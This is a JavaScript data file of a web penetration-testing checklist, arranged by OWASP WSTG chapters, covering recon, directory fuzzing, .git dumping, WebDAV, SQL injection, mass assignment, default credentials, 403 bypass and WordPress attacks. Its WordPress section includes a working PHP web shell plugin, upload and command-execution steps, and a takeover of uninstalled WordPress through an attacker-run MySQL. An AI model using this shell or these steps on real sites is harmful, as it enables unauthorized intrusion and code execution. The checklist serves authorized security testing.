checklist["web_pentest_general"] = [
    {
        chapter: "1. Reconnaissance & fingerprinting (WSTG-INFO)",
        checks: [
            {
                title: "Understand system context",
                description: "Map the app's purpose, software, inputs and roles before testing.",
                code: `# 1. What does the app do, for whom, with which data?
# 2. Identify the software and its version, look in:

- source code
- http headers
- through a changelog file
- through a readme.MD file
- through public github repositories (cs.github.com)

- if a version is found; checkout known vulnerabilities for that version using
    - google
    - exploit-db
    - sploitus

# 3. Links to internal hostnames/apps? Add them to /etc/hosts, test them
# 4. Map the main features and functionality of the application
# 5. List every input (forms, parameters, cookies, headers, uploads)
# 6. Walk the normal flows (register > log in > profile) through Burp
# 7. Note the roles and their permissions (anonymous, user, admin)
`,
                code_language: noCodeAvailableLanguage,
            },
            {
                title: "Review page source & comments",
                description: "Source and comments: credentials, users, hidden paths, hosts, versions.",
                code: `# 1. Read the source/comments of every page: creds, users, paths, versions
Utilize the 'comment extractor' feature within this plugin`,
                code_language: synt_bash,
            },
            {
                title: "CMS scanners (wpscan, joomscan, CMSmap)",
                description: "CMS identified? Run the matching scanner.",
                code: `# 1. If a CMS was identified, run the scanner that matches it

# WordPress: wpscan - https://github.com/wpscanteam/wpscan (full command in chapter 5)
# Joomla: joomscan - https://github.com/OWASP/joomscan
# WordPress, Joomla, Drupal, Moodle: CMSmap - https://github.com/dionach/CMSmap`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "2. Content discovery & configuration (WSTG-CONF)",
        checks: [
            {
                title: "Crawl the website (katana)",
                description: "Crawl the application in a headless browser to collect pages, endpoints, parameters and JavaScript files.",
                code: `# 1. Crawl with katana (headless: also finds JS-built links)
katana -u http://{{RHOST}} -headless -no-incognito | tee katana_output.txt

# Note: check the output for endpoints, parameters and JS files`,
                code_language: synt_bash,
            },
            {
                title: "Directory & file fuzzing (feroxbuster)",
                description: "Brute force directories and files with feroxbuster, starting with a small wordlist and moving to larger ones.",
                code: `# 1. Start with the small 'common' wordlist for quick results
feroxbuster -u http://{{RHOST}} -t 10 -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -x "txt,html,php,asp,aspx,jsp,pdf" -v -k -o feroxbuster_common.txt [--add-slash]

# 2. Continue with the 'medium' wordlist (raft-medium-directories-lowercase)
feroxbuster -u http://{{RHOST}} -t 10 -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt -x "txt,html,php,asp,aspx,jsp,pdf" -v -k -o feroxbuster_medium.txt [--add-slash]

# 3. Still nothing? The big wordlist (slow)
feroxbuster -u http://{{RHOST}} -t 10 -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-big.txt -x "txt,html,php,asp,aspx,jsp,pdf" -v -k -o feroxbuster_big.txt [--add-slash]

# Note: [--add-slash] is optional (remove the brackets to use it)
# Note: match -x to the stack (e.g. php, or asp/aspx for IIS)

# Useful options:
# -t : number of threads
# -x : file extensions to look for
# -k : skip SSL verification
# -r : follow redirects
# --add-slash : appends a slash
# --rate-limit 5 : limit requests to 5 per second (combine with -t)
# -H "Cookie: KEY=VALUE" : scan as a logged-in user`,
                code_language: synt_bash,
            },
            {
                title: "Virtual host fuzzing (ffuf)",
                description: "Fuzz the Host header with ffuf to discover virtual hosts (subdomains) served by the same web server.",
                code: `# 1. Fuzz the Host header ({{RHOST}} must be a hostname, not an IP)
ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt -u http://{{RHOST}}/ -H "Host: FUZZ.{{RHOST}}"

# Note: filter the default page with -fs <size> (or -fw <words>)
# Note: add every vhost found to /etc/hosts and repeat content discovery on it

# Useful options:
# -fs : filter responses on size
# -fw : filter responses on word count`,
                code_language: synt_bash,
            },
            {
                title: "Parameter fuzzing (ffuf)",
                description: "Fuzz GET parameter names with ffuf to find hidden parameters on a page or endpoint.",
                code: `# 1. Fuzz GET parameter names (point -u at a specific page)
ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/burp-parameter-names.txt -u http://{{RHOST}}/?FUZZ=id

# Note: filter the default with -fs/-fw; other sizes = parameter used

# Useful options:
# -fs : filter responses on size
# -fw : filter responses on word count
# -H "key: value" : add header(s), e.g. a session cookie`,
                code_language: synt_bash,
            },
            {
                title: "Exposed .git directory (git-dumper)",
                description: "Dump an exposed /.git/ and search its history for secrets.",
                code: `# 1. Is /.git exposed? (anything but 404; also try /.git/HEAD)
curl -I http://{{RHOST}}/.git/

# 2. Dump the repository into ./git_dump with git-dumper
mkdir git_dump; git-dumper http://{{RHOST}}/.git/ ./git_dump

# 3. Inside the dumped repository, look for sensitive information:
# 3a. Check the config (remote URLs sometimes contain credentials)
cat .git/config

# 3b. Check the commit history for credentials, keys and deleted files
git log # show commits
git log -p # directly show the changes in the commits
git log -p > git_commit_history.txt # log the output of all commits to a textfile

# 3c. Check the other branches for sensitive information
git branch -a # show all branches
git checkout [branch name] # checkout the branch and check the files for any sensitive information
`,
                code_language: synt_bash,
            },
            {
                title: "WebDAV checks",
                description: "WebDAV enabled? Check methods, access and write rights.",
                code: `# 1. Detect WebDAV + allowed methods (PROPFIND, PUT, MOVE, COPY)
# Reference: https://hackviser.com/tactics/pentesting/services/webdav
# Note: replace target.com with the target hostname/ IP
nmap -p 80,443 --script http-methods target.com
nmap -p 80,443 --script http-webdav-scan target.com

# 2. Scan a specific path (see the common paths below)
nmap -p 80 --script http-webdav-scan --script-args http-webdav-scan.path=/webdav/ {{RHOST}}

# Common WebDAV paths:
/webdav/
/dav/
/WebDAV/
/uploads/
/files/
/_vti_bin/
/sharepoint/

# 3. Without credentials: OPTIONS (methods), PROPFIND (listing)
curl -X OPTIONS http://target.com/webdav/
curl -X PROPFIND http://target.com/webdav/

# 4. If it returns 401, try default credentials:
admin:admin
admin:password
webdav:webdav

# 5. Test credentials with PROPFIND (207 = access)
curl -X PROPFIND http://target.com/webdav/ -u admin:admin

# Note: PUT allowed? Upload a shell (blocked? upload .txt, MOVE to .php/.aspx)
`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "3. Input validation (WSTG-INPV)",
        checks: [
            {
                title: "SQL injection checks",
                description: "Put ' in every input and look for SQL errors or changed responses.",
                code: `# 1. Put ' in every input: SQL error, 500 or changed page?
# Inputs to test:
# - forgot-password forms
# - cookies
# - tokens
# - search fields
# - feedback forms
# - login forms
# - registration forms
# - URL parameters
# - etc.
# 2. Confirm: '' should restore it; then manual payloads or sqlmap`,

                code_language: synt_bash,
            },
            {
                title: "Mass assignment",
                description: "Add fields like role/isAdmin to a request - are they stored?",
                code: `# 1. Which fields does the response return? (confirmed, role, isAdmin)
# Example (PG 'Boolean'): changing the e-mail returns the full user

# 1a. Original request (change e-mail address)
POST /settings/email HTTP/1.1
Host: 192.168.124.231
.....

_method=patch&authenticity_token=uSUVZh6NUAqbJaLnpURJ_QO1vMvLDZsrb3HggiJDM67WuCnbNqwL-KSykEvODYbbNTGOXdwVHAIJbAK3RdPGAA&user%5Bemail%5D=test%40test.nl&commit=Change%20email

# 1b. JSON response, containing the 'confirmed' field
{
    "email": "test@test.nl",
    "id": 1,
    "username": "test",
    "confirmed": false, # < original value
    "created_at": "2025-10-27T17:39:41.784Z",
    "updated_at": "2025-10-27T17:39:41.784Z"
}

# 2a. Resend with an extra field: user%5Bconfirmed%5D=true
POST /settings/email HTTP/1.1
Host: 192.168.124.231
.....

_method=patch&authenticity_token=uSUVZh6NUAqbJaLnpURJ_QO1vMvLDZsrb3HggiJDM67WuCnbNqwL-KSykEvODYbbNTGOXdwVHAIJbAK3RdPGAA&user%5Bemail%5D=test%40test.nl&commit=Change%20email&user%5Bconfirmed%5D=true

# 2b. 'confirmed' is now true: vulnerable to mass assignment
{
    "email": "test@test.nl",
    "confirmed": true, # < updated value
    "id": 1,
    "username": "test",
    "created_at": "2025-10-27T17:39:41.784Z",
    "updated_at": "2025-10-27T17:46:57.202Z"
}
`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "4. Authentication & access control (WSTG-ATHN / WSTG-ATHZ)",
        checks: [
            {
                title: "Default credentials",
                description: "Try common default credentials and the software name as username/ password on every login form.",
                code: `# 1. Try common default credentials (username:password)
# Note: [boxname] = machine, [appName] = application, no pass = empty
admin:admin
admin:password
user:password
root:admin
root:password
root:root
[boxname]:admin
[boxname]:password
[appName]:[appName]
admin:no pass
root:no pass

# 2. Try the software name as both username and password
# e.g. wordpress:wordpress, joomla:joomla, nexus:nexus

# 3. Look up the documented default credentials of the product`,
                code_language: synt_bash,
            },
            {
                title: "403-bypass",
                description: "Bypass a 403 with header, path and method tricks (4-ZERO-3).",
                code: `# 1. Run the header-based bypass techniques against the forbidden path (replace /logs). Reference: https://github.com/0xrisec/4-ZERO-3/
403-bypass.sh -u http://{{RHOST}}/logs --header | tee 403_bypass_header.txt

# 2. If that fails, run all known techniques
403-bypass.sh -u http://{{RHOST}}/logs --exploit | tee 403_bypass_exploit.txt

# 3. Look for a different status code or length than the 403
- filter on status, e.g.: 400, 200, 403, 404
- then filter on length, e.g.:
cat 403_bypass_header.txt 403_bypass_exploit.txt | grep "404" | cut -d "," -f 2 | cut -d ":" -f 2 | sort
`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "5. CMS specific checks (WordPress)",
        checks: [
            {
                title: "WordPress - enumeration (wpscan)",
                description: "Enumerate WordPress with wpscan and check versions, plugins, users, interesting files and directory listing.",
                code: `# 1. Version, plugins, themes, backups, DB exports, users and media
# Note: add --api-token <token> (free) to list known vulnerabilities
wpscan -e ap,at,cb,dbe,u,m --url http://{{RHOST}} | tee wpscan_output_all.txt

# 2. Look up known vulnerabilities for the versions found
- Check themes for vulnerabilities
- Check plugins for vulnerabilities
- Check WordPress version for vulnerabilities

# 3. Review the plugins manually, also the ones without a public exploit:
- Any functionality in the plugin that could be abused if it does not contain any exploits?

# 4. Users (authors) found? Brute force their passwords:
- Bruteforce author usernames with rockyou

# 5. Check interesting files and endpoints:
- xmlrpc.php enabled?
- wp-cron.php enabled?
- wp-json enabled?
...

# 6. Directory listing (shows plugins/files wpscan missed):
- Check the following directories for any additional plugins
  - /wp-content/
  - /wp-content/plugins/
  - /wp-content/themes/
  - /wp-content/uploads/`,
                code_language: synt_bash,
            },
            {
                title: "WordPress - uninstalled instance",
                description: "Uninstalled WordPress? Point the installer at your own MySQL, become admin.",
                code: `# 1. Save docker-compose.yml below; start/stop MySQL with:
docker-compose up
docker-compose down

# 2. In the installer: database host = your IP (3306 reachable)
# username, password, databasename
root, temppassword, mysql_tmp

# 3. Finish, log in as admin, upload a malicious plugin (next check)

# docker-compose.yml file
version: '3.8'

services:
  mysql:
    image: mysql:8.0
    container_name: mysql_tmp
    restart: unless-stopped
    environment:
      MYSQL_ROOT_PASSWORD: temppassword
      MYSQL_DATABASE: mysql_tmp
      MYSQL_ROOT_HOST: '%'
    ports:
      - "3306:3306"
    command: --default-authentication-plugin=mysql_native_password
    healthcheck:
      test: ["CMD", "mysqladmin", "ping", "-h", "localhost", "-uroot", "-ptemppassword"]
      interval: 5s
      timeout: 5s
      retries: 10
      start_period: 30s`,
                code_language: synt_markdown,
            },
            {
                title: "WordPress - malicious plugin (RCE)",
                description: "With WordPress admin access, upload a malicious plugin to get remote code execution.",
                code: `# 1. Create shell.php (needs the 'Plugin Name' header)
### --- START PLUGIN CODE --- ###

<?php
/**
 * Plugin Name: shell
 * Plugin URI: https://shell.com
 * Description: shell
 * Version: 1.0
 * Author: 1337
 * Author URI: https://shell.com
 * License: https://nosuchlicense
 */

system($_GET['cmd']);
?>

### --- END PLUGIN CODE --- ###

# 2. Zip the plugin
zip -r shell.zip shell.php

# 3. Upload the zip via Plugins > Add New > Upload Plugin (http://{{RHOST}}/wp-admin/plugin-install.php) and activate it
...

# 4. Execute commands through the plugin URL
http://{{RHOST}}/wp-content/plugins/shell/shell.php?cmd=id`,
                code_language: synt_bash,
            },
        ]
    }
];